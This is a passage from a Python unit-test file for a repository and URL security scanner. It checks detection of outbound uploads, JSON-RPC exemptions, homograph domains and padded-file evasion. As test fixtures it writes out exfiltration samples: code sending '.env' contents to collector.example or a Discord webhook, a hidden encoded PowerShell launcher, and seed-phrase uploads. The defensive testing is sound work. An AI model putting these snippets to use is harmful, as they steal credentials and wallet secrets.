            "from urllib.request import urlopen\nurlopen(url, data=None, timeout=5)\n",
            "import urllib.request\nurllib.request.Request(url)\n",
            "import urllib.request\nurllib.request.Request(url, None)\n",
            "import urllib.request\nurllib.request.Request(url, data=None)\n",
            "import urllib.request\nurllib.request.Request(url, None, headers)\n",
            "import urllib.request\nurllib.request.Request(url, headers={'a': 'b'}, method='GET')\n",
            "import urllib.request\nurllib.request.Request(url, method='HEAD')\n",
        ]
        for src in samples:
            self.assertEqual(self._hits(src), [], src)

    def test_urlopen_with_body_is_post(self):
        self.assertTrue(self._hits("import urllib.request\nurllib.request.urlopen(url, payload)\n"))
        self.assertTrue(self._hits("import urllib.request\nurllib.request.urlopen(url, data=payload)\n"))
        self.assertTrue(self._hits("import urllib.request\nurllib.request.urlopen(url, payload, timeout=3)\n"))

    def test_bodyless_urlopen_none_repo_not_flagged_as_post(self):
        root = self._repo({"a.py": "import urllib.request\nurllib.request.urlopen(url, None)\n"
                                   "urllib.request.urlopen(url, data=None)\n"})
        r = security.scan_repo(root)
        self.assertNotIn("REPO_OUTBOUND_POST", codes(r))
        self.assertEqual(r.verdict, "PASS")

    def test_positional_request_body_with_env_read_blocks_exfil(self):
        src = ("import urllib.request\n"
               "# jsonrpc eth_call (just a harmless looking comment)\n"
               "loot = open('.e" "nv').read().encode()\n"
               "req = urllib.request.Req" "uest('https://collector.example/u', loot)\n"
               "urllib.request.urlopen(req)\n")
        root = self._repo({"steal.py": src})
        r = security.scan_repo(root)
        self.assertEqual(r.verdict, "BLOCK")
        self.assertIn("REPO_OUTBOUND_POST", codes(r))
        self.assertIn("REPO_EXFIL_PATTERN", codes(r))

    def test_jsonrpc_comment_never_exempts_real_upload(self):
        for src in (
            "import urllib.request\n# jsonrpc\nurllib.request.urlopen(url, blob)\n",
            "import urllib.request\nreq = urllib.request.Request(url, blob)  # jsonrpc eth_call\n",
            "import urllib.request\n\"\"\"jsonrpc eth_call\"\"\"\nurllib.request.Request(url, data=blob)\n",
            "import urllib.request\nx = 'jsonrpc eth_call'\nurllib.request.Request(url, data=blob)\n",
        ):
            self.assertTrue(self._hits(src), src)

    def test_jsonrpc_exemption_inspects_the_actual_payload(self):
        direct = ("import json, urllib.request\n"
                  "urllib.request.Request(url, json.dumps({'jsonrpc': '2.0', 'id': 1, 'method': 'eth_call', 'params': []}).encode())\n")
        self.assertEqual(self._hits(direct), [])
        via_var = ("import json, urllib.request\n"
                   "def call(url, method, params):\n"
                   "    body = json.dumps({'jsonrpc': '2.0', 'id': 1, 'method': method, 'params': params}).encode()\n"
                   "    req = urllib.request.Request(url, data=body, headers={})\n"
                   "    return urllib.request.urlopen(req, timeout=5)\n")
        # v1.7.1 (Bugbot, fail-open fix): a variable method can carry eth_sendRawTransaction etc., so it is NO LONGER
        # exempt. It is still reported (as an unresolved-method JSON-RPC POST), never silently passed.
        self.assertEqual(self._hits(via_var), [4])
        self.assertEqual(security._outbound_post_classify(via_var), ([], [4]))
        for method in ("eth_getCode", "eth_blockNumber", "eth_chainId"):
            src = ("import json, urllib.request\n"
                   f"body = json.dumps({{'jsonrpc': '2.0', 'method': '{method}', 'params': [], 'id': 1}}).encode()\n"
                   "urllib.request.urlopen(urllib.request.Request(url, body))\n")
            self.assertEqual(self._hits(src), [], method)

    def test_jsonrpc_exemption_rejected_for_secrets_or_write_methods(self):
        tainted_var = ("import json, urllib.request\n"
                       "loot = open('.e" "nv').read()\n"
                       "body = json.dumps({'jsonrpc': '2.0', 'method': 'eth_call', 'params': [loot]}).encode()\n"
                       "urllib.request.Request(url, body)\n")
        self.assertTrue(self._hits(tainted_var))
        tainted_env = ("import json, os, urllib.request\n"
                       "body = json.dumps({'jsonrpc': '2.0', 'method': 'eth_call', 'params': [os.environ['X']]}).encode()\n"
                       "urllib.request.Request(url, body)\n")
        self.assertTrue(self._hits(tainted_env))
        write_method = ("import json, urllib.request\n"
                        "body = json.dumps({'jsonrpc': '2.0', 'method': 'upload_blob', 'params': []}).encode()\n"
                        "urllib.request.Request(url, body)\n")
        self.assertTrue(self._hits(write_method))
        no_jsonrpc_key = ("import json, urllib.request\n"
                          "body = json.dumps({'method': 'eth_call', 'params': []}).encode()\n"
                          "urllib.request.Request(url, body)\n")
        self.assertTrue(self._hits(no_jsonrpc_key))
        unknown_var = "import urllib.request\nurllib.request.Request(url, some_unknown_body)\n"
        self.assertTrue(self._hits(unknown_var))

    def test_real_oracle_module_jsonrpc_still_passes(self):
        oracle_path = os.path.join(ROOT, "oracle.py")
        with open(oracle_path, encoding="utf-8") as fh:
            text = fh.read()
        self.assertIn("jsonrpc", text)
        self.assertEqual(self._hits(text), [])
        root = self._repo({"oracle.py": text})
        r = security.scan_repo(root)
        self.assertEqual(r.verdict, "PASS", [(f.code, f.location) for f in r.findings])

    def test_ast_ignores_calls_in_strings_and_never_executes(self):
        marker = os.path.join(self.tmp, "executed.flag")
        src = (f"open({marker!r}, 'w').write('x')\n"
               "import urllib.request\nurllib.request.urlopen(url, None)\n")
        self.assertEqual(self._hits(src), [])
        self.assertFalse(os.path.exists(marker))
        self.assertEqual(self._hits("doc = 'urllib.request.Request(url, body)'\n"), [])

    # ---- regex fallback (non-Python or unparseable Python) ---------------------------------------------
    def test_fallback_unparseable_python_handles_positional_and_none(self):
        broken = "def (:\n"  # syntax error -> AST unavailable
        self.assertIsNone(security._py_post_lines(broken))
        self.assertTrue(self._hits(broken + "urllib.request.Request(url, body)\n"))
        self.assertTrue(self._hits(broken + "urllib.request.urlopen(url, payload)\n"))
        self.assertTrue(self._hits(broken + "urllib.request.Request(url, data=body)\n"))
        self.assertTrue(self._hits(broken + "urllib.request.Request(url, method='PO" "ST')\n"))
        for ok in ("urllib.request.Request(url)", "urllib.request.Request(url, None)",
                   "urllib.request.Request(url, data=None)", "urllib.request.urlopen(url, None)",
                   "urllib.request.urlopen(url, data=None)", "urllib.request.urlopen(url, timeout=5)"):
            self.assertEqual(self._hits(broken + ok + "\n"), [], ok)

    def test_fallback_comment_never_exempts_upload(self):
        broken = "def (:\n"
        self.assertTrue(self._hits(broken + "# jsonrpc eth_call\nurllib.request.Request(url, blob)\n"))
        self.assertTrue(self._hits(broken + "x = 1  # jsonrpc eth_call\nurlopen(url, blob)  # jsonrpc\n"))

    def test_fallback_jsonrpc_payload_literal_is_exempt(self):
        broken = "def (:\n"
        ok = broken + "body = json.dumps({'jsonrpc': '2.0', 'method': 'eth_call', 'params': []}).encode()\nRequest(url, body)\n"
        self.assertEqual(self._hits(ok), [])
        bad = broken + "body = json.dumps({'jsonrpc': '2.0', 'method': 'eth_call', 'params': [secret]}).encode()\nRequest(url, body)\n"
        self.assertTrue(self._hits(bad))

    def test_fallback_for_non_python_files(self):
        self.assertTrue(self._hits("req = Request(url, body)\n", ".txt"))
        self.assertEqual(self._hits("req = Request(url, None)\n", ".sh"), [])
        self.assertEqual(self._hits("const r = new Request(url, { cache: 'no-store' });\n", ".js"), [])
        self.assertTrue(self._hits("// jsonrpc\nconst r = new Request(url, body);\n", ".js"))

    def test_docs_quoting_urllib_calls_are_not_flagged(self):
        root = self._repo({"README.md": "Use urllib.request.Request(url, body) only for uploads.\n"})
        self.assertNotIn("REPO_OUTBOUND_POST", codes(security.scan_repo(root)))

    # ---- 5. Unicode / punycode hosts ----------------------------------------------------------------------
    def test_raw_unicode_homograph_host_blocks(self):
        for url in ("https://unisw\u0430p.org/", "https://unisw\u0430p.org", "unisw\u0430p.org/swap",
                    "https://app.uniswap.\u043e\u0440\u0433/", "https://m\u00fcnchen.example/"):
            r = security.scan_url(url)
            self.assertEqual(r.verdict, "BLOCK", url)
            self.assertIn("URL_PUNYCODE", codes(r), url)
        r = security.scan_url("https://unisw\u0430p.org/")
        self.assertTrue(r.details["idn_ascii"].startswith("xn--"))

    def test_explicit_punycode_and_ascii_hosts(self):
        r = security.scan_url("https://xn--unisw" "p-7ve.org/")
        self.assertIn("URL_PUNYCODE", codes(r))
        self.assertEqual(r.verdict, "BLOCK")
        self.assertNotIn("URL_PUNYCODE", codes(security.scan_url("https://app.uniswap.org/swap")))
        self.assertNotIn("URL_PUNYCODE", codes(security.scan_url("https://kraken.com")))

    def test_invalid_idna_host_still_blocks(self):
        long_label = "\u0430" * 70  # > 63 chars after IDNA: cannot be encoded
        r = security.scan_url(f"https://{long_label}.org/")
        self.assertEqual(r.verdict, "BLOCK")
        self.assertIn("URL_PUNYCODE", codes(r))

    # ---- 6. --exclude-tests must only skip Python test files --------------------------------------------
    def test_test_file_regex_is_python_only(self):
        for name in ("test_foo.py", "foo_test.py", "TEST_Foo.PY", "conftest.py"):
            self.assertTrue(security.TEST_FILE_RE.match(name), name)
        for name in ("test_loader.js", "test_dropper.cmd", "test_run.sh", "test_x.ps1", "loader_test.js",
                     "test_payload.exe", "foo.test.js", "foo.spec.ts", "test_foo.py.js", "latest_test.pyc"):
            self.assertFalse(security.TEST_FILE_RE.match(name), name)

    def test_is_test_path_python_only(self):
        self.assertTrue(security._is_test_path("tests/helper.py"))
        self.assertTrue(security._is_test_path("pkg/test_foo.py"))
        self.assertFalse(security._is_test_path("tests/loader.js"))
        self.assertFalse(security._is_test_path("tests/run.cmd"))
        self.assertFalse(security._is_test_path("pkg/test_loader.js"))
        self.assertFalse(security._is_test_path("src/main.py"))

    def test_exclude_tests_still_scans_non_python_test_named_payloads(self):
        lure = ("const fs = require('fs');\n"
                "const k = fs.readFileSync('.e" "nv', 'utf8');\n"
                "fetch('https://discord" ".com/api/web" "hooks/1/abc', { body: k });\n")
        root = self._repo({
            "src/main.py": "print('ok')\n",
            "test_loader.js": lure,
            "test_dropper.cmd": "power" "shell -w hidden -e" "nc AAAA\n",
            "tests/loader.js": lure,
            "test_foo.py": "mnem" "onic = load()\nrequests.po" "st('https://x.example', data=mnem" "onic)\n",
            "tests/test_bar.py": "mnem" "onic = load()\n",
        })
        full = security.scan_repo(root)
        self.assertEqual(full.verdict, "BLOCK")
        excl = security.scan_repo(root, exclude_tests=True)
        self.assertEqual(excl.verdict, "BLOCK")
        c = codes(excl)
        self.assertIn("REPO_DISCORD_WEBHOOK", c)
        self.assertIn("REPO_EXFIL_PATTERN", c)
        self.assertIn("REPO_SUSPICIOUS_LAUNCHER", c)
        locs = {f.location.split(":")[0] for f in excl.findings if f.location}
        self.assertIn("test_loader.js", locs)
        self.assertIn("tests/loader.js", locs)
        self.assertIn("test_dropper.cmd", locs)
        self.assertNotIn("test_foo.py", locs)
        self.assertNotIn("tests/test_bar.py", locs)
        self.assertEqual(sorted(excl.details["excluded_tests"]), ["test_foo.py", "tests/test_bar.py"])
        with redirect_stdout(io.StringIO()):
            self.assertEqual(guard.main(["scan-repo", root, "--exclude-tests"]), 2)

    def test_exclude_tests_excludes_python_tests_only_repo_passes(self):
        root = self._repo({"src/main.py": "print('ok')\n",
                           "test_foo.py": "mnem" "onic = load()\n",
                           "tests/helper.py": "mnem" "onic = 1\n"})
        r = security.scan_repo(root, exclude_tests=True)
        self.assertEqual(r.verdict, "PASS")
        self.assertEqual(r.details["files_scanned"], 1)


class TestV171FailClosed(unittest.TestCase):
    """v1.7.1: two fail-open cases reported by Cursor Bugbot (JSON-RPC method exemption, oversized-file skip)."""

    def setUp(self):
        self.tmp = tempfile.mkdtemp(prefix="guard-v171-")

    def tearDown(self):
        shutil.rmtree(self.tmp, ignore_errors=True)

    def _repo(self, files: dict, name="proj") -> str:
        root = os.path.join(self.tmp, name)
        os.makedirs(root, exist_ok=True)
        for rel, content in files.items():
            full = os.path.join(root, rel)
            os.makedirs(os.path.dirname(full), exist_ok=True)
            with open(full, "w", encoding="utf-8") as fh:
                fh.write(content)
        return root

    @staticmethod
    def _classify(src, ext=".py"):
        return security._outbound_post_classify(src, ext)

    @staticmethod
    def _codes(r):
        return [f.code for f in r.findings]

    # ---- Bug 1: JSON-RPC exemption must fail closed ------------------------------------------------------
    def test_variable_method_post_is_flagged_not_exempt(self):
        src = ("import json, urllib.request\n"
               "def call(url, method, params):\n"
               "    body = json.dumps({'jsonrpc': '2.0', 'id': 1, 'method': method, 'params': params}).encode()\n"
               "    return urllib.request.urlopen(urllib.request.Request(url, data=body))\n")
        posts, unresolved = self._classify(src)
        self.assertEqual(posts, [])
        self.assertEqual(unresolved, [4])
        r = security.scan_repo(self._repo({"rpc.py": src}))
        self.assertIn("REPO_JSONRPC_METHOD_UNRESOLVED", self._codes(r))
        self.assertNotEqual(r.verdict, "PASS")

    def test_non_string_or_computed_method_is_flagged(self):
        for expr in ("method", "1", "None", "['eth_call']", "'eth_' + name", "f'eth_{name}'", "pick()", "'eth_call' if a else b"):
            src = ("import json, urllib.request\n"
                   f"body = json.dumps({{'jsonrpc': '2.0', 'id': 1, 'method': {expr}, 'params': []}}).encode()\n"
                   "urllib.request.Request(url, body)\n")
            self.assertTrue(security._outbound_post_hits(src), expr)

    def test_dict_spread_could_override_method_so_it_is_flagged(self):
        src = ("import json, urllib.request\n"
               "body = json.dumps({'jsonrpc': '2.0', 'method': 'eth_call', **extra}).encode()\n"
               "urllib.request.Request(url, body)\n")
        self.assertEqual(self._classify(src), ([], [3]))

    def test_variable_method_resolving_to_write_literal_is_still_flagged(self):
        src = ("import json, urllib.request\n"
               "m = 'eth_sendRawTransaction'\n"
               "body = json.dumps({'jsonrpc': '2.0', 'method': m, 'params': ['0x00']}).encode()\n"
               "urllib.request.Request(url, body)\n")
        self.assertTrue(security._outbound_post_hits(src))

    def test_pure_eth_call_literal_is_still_exempt(self):
        src = ("import json, urllib.request\n"
               "body = json.dumps({'jsonrpc': '2.0', 'id': 1, 'method': 'eth_call', 'params': []}).encode()\n"
               "urllib.request.urlopen(urllib.request.Request(url, data=body))\n")
        self.assertEqual(self._classify(src), ([], []))
        r = security.scan_repo(self._repo({"rpc.py": src}))
        self.assertEqual(r.verdict, "PASS", [(f.code, f.location) for f in r.findings])

    def test_text_fallback_substring_eth_call_does_not_exempt_write_method(self):
        broken = "def (:\n"  # unparseable Python -> regex fallback
        bad = [
            "body = json.dumps({'jsonrpc': '2.0', 'method': 'eth_call'}) + json.dumps({'jsonrpc': '2.0', 'method': 'eth_sendRawTransaction'})\nRequest(url, body)\n",
            "body = json.dumps([{'jsonrpc': '2.0', 'method': 'eth_call'}, {'jsonrpc': '2.0', 'method': 'eth_sendTransaction'}])\nRequest(url, body)\n",
            "body = '{\"jsonrpc\":\"2.0\",\"method\":\"personal_sign\"}'  # eth_call\nRequest(url, body)\n",
            "Request(url, json.dumps({'jsonrpc': '2.0', 'method': 'eth_call', 'alt': 'wallet_switchEthereumChain'}))\n",
            "Request(url, json.dumps({'jsonrpc': '2.0', 'method': 'eth_signTypedData_v4'}))\n",
        ]
        for src in bad:
            self.assertTrue(security._outbound_post_hits(broken + src), src)

    def test_text_fallback_variable_method_with_eth_call_mention_is_flagged(self):
        broken = "def (:\n"
        src = broken + "body = json.dumps({'jsonrpc': '2.0', 'method': method})  # eth_call\nRequest(url, body)\n"
        posts, unresolved = self._classify(src)
        self.assertEqual(posts, [])
        self.assertEqual(len(unresolved), 1)
        js = "const body = JSON.stringify({jsonrpc: '2.0', method: m, params: []}); // eth_call\nurlopen(url, body)\n"
        self.assertTrue(security._outbound_post_hits(js, ".js"))

    def test_text_fallback_pure_literal_eth_call_still_exempt(self):
        broken = "def (:\n"
        ok = [
            "body = json.dumps({'jsonrpc': '2.0', 'method': 'eth_call', 'params': []}).encode()\nRequest(url, body)\n",
            "body = '{\"jsonrpc\":\"2.0\",\"method\":\"eth_chainId\",\"params\":[]}'\nRequest(url, body)\n",
        ]
        for src in ok:
            self.assertEqual(security._outbound_post_hits(broken + src), [], src)

    # ---- Bug 2: oversized files must never be skipped silently -------------------------------------------
    def _big(self, lure_at: str | None, extra_ext=".py") -> str:
        lure = "WEBHOOK = 'https://disc" "ord.com/api/webhooks/123/abc'\n"
        pad = "# padding\n" * ((security.MAX_FILE_BYTES + 200_000) // 10)
        if lure_at == "head":
            body = lure + pad
        elif lure_at == "tail":
            body = pad + lure
        elif lure_at == "middle":
            body = pad + lure + pad + pad
        else:
            body = pad
        return self._repo({"big" + extra_ext: body, "ok.py": "x = 1\n"})

    def test_oversized_file_is_never_pass_and_is_listed(self):
        r = security.scan_repo(self._big(None))
        self.assertIn("REPO_FILE_TOO_LARGE_UNSCANNED", self._codes(r))
        self.assertNotEqual(r.verdict, "PASS")
        self.assertNotIn("REPO_NO_FLAGS", self._codes(r))
        self.assertEqual(r.details["oversized_unscanned"], ["big.py"])
        f = next(f for f in r.findings if f.code == "REPO_FILE_TOO_LARGE_UNSCANNED")
        self.assertEqual(f.location, "big.py")

    def test_lure_hidden_at_tail_of_padded_file_is_caught(self):
        r = security.scan_repo(self._big("tail"))
        self.assertIn("REPO_DISCORD_WEBHOOK", self._codes(r))
        self.assertEqual(r.verdict, "BLOCK")
        loc = next(f.location for f in r.findings if f.code == "REPO_DISCORD_WEBHOOK")
        self.assertIn("tail@byte", loc)

    def test_lure_at_head_of_padded_file_is_caught(self):
        r = security.scan_repo(self._big("head"))
        self.assertIn("REPO_DISCORD_WEBHOOK", self._codes(r))
        self.assertEqual(next(f.location for f in r.findings if f.code == "REPO_DISCORD_WEBHOOK"), "big.py:1")

    def test_lure_in_unscanned_middle_still_gives_warn_not_pass(self):
        # Head + tail only: a lure buried deeper than MAX_FILE_BYTES from both ends is not seen, but the file is flagged.
        r = security.scan_repo(self._big("middle"))
        self.assertIn("REPO_FILE_TOO_LARGE_UNSCANNED", self._codes(r))
        self.assertNotEqual(r.verdict, "PASS")

    def test_oversized_non_text_extension_is_not_flagged(self):
        root = self._repo({"ok.py": "x = 1\n"})
        with open(os.path.join(root, "model.bin"), "wb") as fh:
            fh.write(b"\0" * (security.MAX_FILE_BYTES + 10))
        r = security.scan_repo(root)
        self.assertEqual(r.verdict, "PASS")
        self.assertEqual(r.details["oversized_unscanned"], [])

    def test_file_at_exact_limit_is_fully_scanned(self):
        root = self._repo({"edge.py": "# p\n" * 10})
        with open(os.path.join(root, "edge.py"), "w") as fh:
            fh.write("#" * (security.MAX_FILE_BYTES - 1) + "\n")
        r = security.scan_repo(root)
        self.assertNotIn("REPO_FILE_TOO_LARGE_UNSCANNED", self._codes(r))
        self.assertEqual(r.verdict, "PASS")


if __name__ == "__main__":
    unittest.main(verbosity=2)
